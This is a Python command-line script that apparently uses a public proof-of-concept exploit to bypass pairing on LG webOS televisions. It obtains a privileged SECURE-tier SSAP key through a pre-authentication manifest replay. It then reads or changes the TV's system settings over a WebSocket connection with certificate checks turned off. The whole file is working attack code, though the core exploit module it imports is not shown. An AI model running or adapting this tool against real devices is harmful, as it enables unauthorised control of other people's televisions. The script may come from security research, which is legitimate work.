#!/usr/bin/env python3
"""priv_settings.py -- use the pre-auth manifest replay to obtain a SECURE-tier
SSAP key (READ/WRITE_SETTINGS), then read or write TV settings.

    python3 priv_settings.py <tv-ip> read  [category]
    python3 priv_settings.py <tv-ip> write <category> <key>=<value> [<key>=<value>...]
"""
import asyncio, json, os, ssl, sys
# SSD's public sync-demo PoC (exploit.py) is not shipped here; see lgtv/vendor/README.md.
SSD_DIR = os.environ.get("LG_SSD_DIR") or os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "vendor", "ssd")
sys.path.insert(0, SSD_DIR)
import websockets  # noqa: E402
import exploit as E  # noqa: E402

KEYFILE = os.path.join(SSD_DIR, "secure.key")


async def session(ip, actions):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    async with websockets.connect("wss://%s:3001" % ip, ssl=ctx) as ws:
        task = asyncio.create_task(E._recv_loop(ws))
        try:
            key = await E.acquire_a2(ws)
            print("[+] got a SECURE-tier key", file=sys.stderr)
            for action in actions:
                if action[0] == "read":
                    cat = action[1]
                    keys = action[2] if len(action) > 2 else []
                    r = await E._send(ws, {"type": "request",
                                           "uri": "ssap://settings/getSystemSettings",
                                           "payload": {"category": cat, "keys": keys}}, timeout=12)
                    print("== %s ==" % cat)
                    print(json.dumps(r, indent=1)[:3000])
                else:
                    cat, kv = action[1], action[2]
                    settings = dict(p.split("=", 1) for p in kv)
                    r = await E._send(ws, {"type": "request",
                                           "uri": "ssap://settings/setSystemSettings",
                                           "payload": {"category": cat, "settings": settings}}, timeout=12)
                    print("== set %s %s -> %s" % (cat, settings, json.dumps(r)[:300]))
                    v = await E._send(ws, {"type": "request",
                                           "uri": "ssap://settings/getSystemSettings",
                                           "payload": {"category": cat, "keys": list(settings)}}, timeout=12)
                    print("   readback: %s" % json.dumps(v)[:400])
        finally:
            task.cancel()


def main(argv):
    ip = argv[0]
    if argv[1] == "read":
        if len(argv) >= 4:
            acts = [("read", argv[2], argv[3].split(","))]
        else:
            acts = [("read", c) for c in argv[2:]] or [("read", "picture")]
    else:
        acts = [("write", argv[2], argv[3:])]
    asyncio.run(session(ip, acts))


if __name__ == "__main__":
    main(sys.argv[1:])
